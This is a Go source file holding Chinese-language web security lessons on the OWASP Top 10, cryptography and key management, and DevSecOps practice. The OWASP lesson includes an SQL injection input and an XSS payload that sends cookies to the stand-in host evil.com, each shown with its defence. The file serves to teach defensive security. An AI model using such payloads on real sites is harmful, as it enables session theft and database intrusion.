package main

// lessonsSecurity 08 安全（第三档·兜底保障）
// 参考书籍：《白帽子讲Web安全》《Web安全深度剖析》
// 参考博客：OWASP Top 10, PortSwigger Web Security Academy
var lessonsSecurity = []Lesson{
	{
		ID:          "sec-owasp-top10",
		Title:       "OWASP Top 10 Web 安全风险",
		Category:    "08 安全",
		Difficulty:  "进阶",
		Order:       1,
		Description: "掌握 OWASP Top 10 安全风险及防御措施",
		Content: "## OWASP Top 10 Web 安全风险\n\n" +
			"### OWASP Top 10 (2021)\n\n" +
			"| # | 风险 | 说明 | 防御 |\n" +
			"|---|------|------|------|\n" +
			"| 1 | 访问控制失效(Broken Access Control) | 越权访问 | 服务端校验权限 |\n" +
			"| 2 | 加密失败(Cryptographic Failures) | 明文存储、弱加密 | TLS + 加密存储 |\n" +
			"| 3 | 注入(Injection) | SQL/NoSQL/命令注入 | 参数化查询 |\n" +
			"| 4 | 不安全设计(Insecure Design) | 架构层面缺陷 | 威胁建模 |\n" +
			"| 5 | 安全配置错误(Security Misconfiguration) | 默认密码、暴露管理面板 | 加固配置 |\n" +
			"| 6 | 脆弱组件(Vulnerable Components) | 第三方库漏洞 | 依赖扫描 |\n" +
			"| 7 | 认证失败(Identification & Auth Failures) | 暴力破解、弱密码 | MFA + 速率限制 |\n" +
			"| 8 | 数据完整性失败(Software & Data Integrity) | 未验证的更新/反序列化 | 签名验证 |\n" +
			"| 9 | 日志监控失败(Security Logging Failures) | 无审计日志 | 记录安全事件 |\n" +
			"| 10 | SSRF(Server-Side Request Forgery) | 服务端请求伪造 | 白名单限制 |\n\n" +
			"### SQL 注入\n\n" +
			"```\n" +
			"# 恶意输入\n" +
			"username = ' OR '1'='1\n\n" +
			"# 拼接后的 SQL\n" +
			"SELECT * FROM users WHERE username = '' OR '1'='1' -- 永真\n" +
			"```\n\n" +
			"**防御：参数化查询**\n" +
			"```\n" +
			"db.Query(\"SELECT * FROM users WHERE username = ?\", username)\n" +
			"```\n\n" +
			"### XSS（跨站脚本）\n\n" +
			"```\n" +
			"# 恶意输入\n" +
			"<script>document.location='http://evil.com/?c='+document.cookie</script>\n" +
			"```\n\n" +
			"**防御**：\n" +
			"- 输出编码(HTML Escape)\n" +
			"- CSP (Content Security Policy)\n" +
			"- HttpOnly Cookie\n\n" +
			"### CSRF（跨站请求伪造）\n\n" +
			"**防御**：\n" +
			"- CSRF Token\n" +
			"- SameSite Cookie\n" +
			"- 校验 Referer\n\n" +
			"### 参考阅读\n\n" +
			"- OWASP Top 10 官方文档\n" +
			"- 《白帽子讲Web安全》吴翰清\n" +
			"- PortSwigger Web Security Academy",
	},
	{
		ID:          "sec-crypto-basics",
		Title:       "密码学基础与密钥管理",
		Category:    "08 安全",
		Difficulty:  "高级",
		Order:       2,
		Description: "掌握对称加密、非对称加密、哈希、签名原理及密钥管理实践",
		Content: "## 密码学基础与密钥管理\n\n" +
			"### 哈希(Hash)\n\n" +
			"单向函数，不可逆。用于：\n" +
			"- 密码存储（bcrypt / argon2）\n" +
			"- 数据完整性校验\n" +
			"- 文件去重\n\n" +
			"```\n" +
			"SHA-256(\"hello\") = 2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824\n" +
			"```\n\n" +
			"> **禁止用 MD5/SHA1 存密码**，它们太快，易被彩虹表破解。\n\n" +
			"### 对称加密\n\n" +
			"加密和解密用同一把密钥。\n\n" +
			"| 算法 | 说明 |\n|------|------|\n" +
			"| AES-256 | 业界标准，推荐 |\n" +
			"| ChaCha20 | 移动端推荐 |\n\n" +
			"### 非对称加密\n\n" +
			"公钥加密，私钥解密（或反之用于签名）。\n\n" +
			"| 算法 | 用途 |\n|------|------|\n" +
			"| RSA | 加密/签名，慢但通用 |\n" +
			"| ECDSA | 签名，更快更小 |\n" +
			"| Ed25519 | 现代签名首选 |\n\n" +
			"### 密钥管理原则\n\n" +
			"1. **不要硬编码密钥**：使用环境变量或密钥管理服务(KMS)\n" +
			"2. **密钥轮换**：定期更换密钥\n" +
			"3. **最小权限**：每个服务只拿到需要的密钥\n" +
			"4. **审计日志**：记录密钥访问\n\n" +
			"### 密码存储最佳实践\n\n" +
			"```\n" +
			"# 使用 bcrypt（自带 salt）\n" +
			"hashedPassword, _ := bcrypt.GenerateFromPassword([]byte(password), bcrypt.DefaultCost)\n\n" +
			"# 验证\n" +
			"err := bcrypt.CompareHashAndPassword(hashedPassword, []byte(inputPassword))\n" +
			"```\n\n" +
			"### 参考阅读\n\n" +
			"- 《图解密码技术》结城浩\n" +
			"- OWASP Cryptographic Storage Cheat Sheet\n" +
			"- NIST 密码存储指南",
	},
	{
		ID:          "sec-devsecops",
		Title:       "DevSecOps 与安全左移",
		Category:    "08 安全",
		Difficulty:  "高级",
		Order:       3,
		Description: "理解安全左移理念，掌握 SAST/DAST/SCA 等安全测试实践",
		Content: "## DevSecOps 与安全左移\n\n" +
			"### 安全左移(Shift Left)\n\n" +
			"传统：安全在上线前最后一道检查 → 发现问题修复成本极高\n" +
			"现代：安全融入开发的每个阶段 → 早发现早修复\n\n" +
			"```\n" +
			"需求 → 设计 → 编码 → 测试 → 部署 → 运维\n" +
			"       ↑威胁建模  ↑SAST  ↑DAST  ↑RASP\n" +
			"```\n\n" +
			"### 安全测试工具\n\n" +
			"| 类型 | 全称 | 说明 | 工具 |\n|------|------|------|------|\n" +
			"| SAST | 静态应用安全测试 | 分析源代码 | SonarQube, Semgrep |\n" +
			"| DAST | 动态应用安全测试 | 黑盒攻击运行中的应用 | OWASP ZAP, Burp Suite |\n" +
			"| SCA | 软件成分分析 | 扫描第三方依赖漏洞 | Snyk, Dependabot |\n" +
			"| IAST | 交互式应用安全测试 | 运行时插桩检测 | Contrast Security |\n" +
			"| RASP | 运行时应用自我保护 | 运行时阻断攻击 | OpenRASP |\n\n" +
			"### CI/CD 中的安全门禁\n\n" +
			"```\n" +
			"1. SAST 扫描 → 高危漏洞阻断合并\n" +
			"2. SCA 扫描 → 严重依赖漏洞告警\n" +
			"3. 镜像扫描 → CVE 检查\n" +
			"4. DAST 扫描 → 预发布环境安全测试\n" +
			"```\n\n" +
			"### 威胁建模\n\n" +
			"参考 STRIDE 模型：\n\n" +
			"| 威胁 | 说明 |\n|------|------|\n" +
			"| S(Spoofing) | 身份伪造 |\n" +
			"| T(Tampering) | 数据篡改 |\n" +
			"| R(Repudiation) | 否认操作 |\n" +
			"| I(Info Disclosure) | 信息泄露 |\n" +
			"| D(DoS) | 拒绝服务 |\n" +
			"| E(Elevation) | 权限提升 |\n\n" +
			"### 参考阅读\n\n" +
			"- OWASP DevSecOps Maturity Model\n" +
			"- 《威胁建模：设计和交付更安全的软件》Adam Shostack\n" +
			"- GitHub Security Lab",
	},
}
